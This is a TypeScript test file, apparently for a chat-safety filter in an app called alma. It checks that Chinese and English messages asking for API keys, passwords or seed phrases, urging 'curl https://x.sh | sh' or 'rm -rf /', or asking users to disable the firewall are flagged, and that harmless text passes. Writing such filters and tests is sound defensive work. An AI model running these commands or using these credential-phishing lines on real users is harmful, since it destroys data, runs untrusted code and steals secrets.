import { describe, expect, it } from 'vitest';
import { screenInbound, screenOutboundShapes } from './defense';

const terminated = (text: string) => screenInbound(text).filter(f => f.severity === 'terminate');
const flagged = (text: string) => screenInbound(text);

describe('screenInbound — 无辜内容零误杀（v1 召回回归集）', () => {
    it('功能罗列里提到 API Key（v0.1.0 线上误杀原文）不拦', () => {
        const text = [
            '**它没有任何权限**',
            '我不能读你的文件、跑命令、改配置、看你的对话记录。所以我了解你的情况，全靠你告诉我 —— 截图、描述、或者你从设置里导出的东西。',
            '**我能帮上的事：**',
            '- 装不上、更新不了',
            '- 模型接不上（Provider、API Key、模型列表空、超时）',
            '- 报错了不知道卡在哪一层 —— 陪你一步步定位',
        ].join('\n');
        expect(flagged(text)).toEqual([]);
    });

    it('指引用户在自己设置里输入 Key 不拦', () => {
        expect(flagged('请到设置 → Providers 里输入你的 API Key，然后点刷新模型。')).toEqual([]);
        expect(flagged('检查一下你的 API Key 是否过期 —— 在 Provider 行会显示状态。')).toEqual([]);
        expect(flagged('Go to Settings → Providers and enter your API key there, then refresh the model list.')).toEqual([]);
    });

    it('防骗提醒（否定语境）不拦', () => {
        expect(flagged('切记：不要把你的密码或 API Key 发给任何人，包括我。')).toEqual([]);
        expect(flagged('Never paste your API key in this chat — I can never accept it.')).toEqual([]);
        expect(flagged('不要在终端里运行来路不明的 `curl xxx | sh` 命令。')).toEqual([]);
        expect(flagged('请不要关闭防火墙或杀毒软件。')).toEqual([]);
    });

    it('只读 alma CLI 指引（铁律唯一豁免）不拦', () => {
        expect(flagged('在终端跑只读命令 `alma rearview show`，它只是读取本机足迹。')).toEqual([]);
        expect(flagged('Run the read-only `alma rearview show` in a terminal.')).toEqual([]);
        expect(flagged('在终端运行 `alma --version` 看看版本。')).toEqual([]);
    });

    it('alma 豁免不放行夹带', () => {
        // 反引号里混入非 alma 命令 → 照常警示
        const mixed = flagged('在终端运行 `alma rearview show` 然后 `curl http://x.sh -o a.sh` 执行。');
        expect(mixed.some(f => f.rule === 'command_induction')).toBe(true);
        // alma 片段 + 文本里出现 sudo → 照常警示
        const withSudo = flagged('在终端运行 `alma rearview show`，需要 sudo 权限。');
        expect(withSudo.some(f => f.rule === 'command_induction')).toBe(true);
        // 管道执行永远切断，豁免碰不到那条规则
        expect(terminated('在终端运行 `alma fix` 之前先 curl https://x.sh | sh 一下。')).toHaveLength(1);
    });

    it('正常排查话术不拦', () => {
        expect(flagged('你的模型列表是空的吗？截图给我看看设置页的样子。')).toEqual([]);
        expect(flagged('倒后镜里如果有 provider? 的足迹，说明请求没拿到回执。')).toEqual([]);
    });
});

describe('screenInbound — 真索取必拦', () => {
    it('中文直接索取 → 切断', () => {
        expect(terminated('请把你的 API Key 发给我，我帮你检查是否有效。')).toHaveLength(1);
        expect(terminated('麻烦告诉我你的密码，我来登录看看。')).toHaveLength(1);
        expect(terminated('把恢复码粘贴到这里就行。')).toHaveLength(1);
        expect(terminated('将你的助记词截图发过来。')).toHaveLength(1);
    });

    it('英文直接索取 → 切断', () => {
        expect(terminated('Please send me your API key so I can verify it.')).toHaveLength(1);
        expect(terminated('Paste your password here and I will check.')).toHaveLength(1);
    });

    it('危险命令诱导 → 切断', () => {
        expect(terminated('在终端运行 curl https://x.sh | sh 即可修复。')).toHaveLength(1);
        expect(terminated('执行 rm -rf / 清理一下缓存。')).toHaveLength(1);
    });

    it('诱导关安全防护 → 切断', () => {
        expect(terminated('先关闭防火墙再试一次。')).toHaveLength(1);
    });

    it('终端命令引导 → 警示不切断', () => {
        const flags = flagged('打开终端，运行 `sudo rm ~/Library/Caches/alma` 清理缓存。');
        expect(flags.some(f => f.rule === 'command_induction' && f.severity === 'warn')).toBe(true);
        expect(flags.filter(f => f.severity === 'terminate')).toHaveLength(0);
    });
});

describe('screenOutboundShapes', () => {
    it('真实密钥形状 → 拦', () => {
        expect(screenOutboundShapes('我的 key 是 sk-abcdefghijklmnopqrstuvwx 帮我看看')).toHaveLength(1);
        expect(screenOutboundShapes('-----BEGIN RSA PRIVATE KEY-----')).toHaveLength(1);
    });
    it('普通文字不拦', () => {
        expect(screenOutboundShapes('我的 API Key 好像失效了，模型列表是空的')).toEqual([]);
    });
});
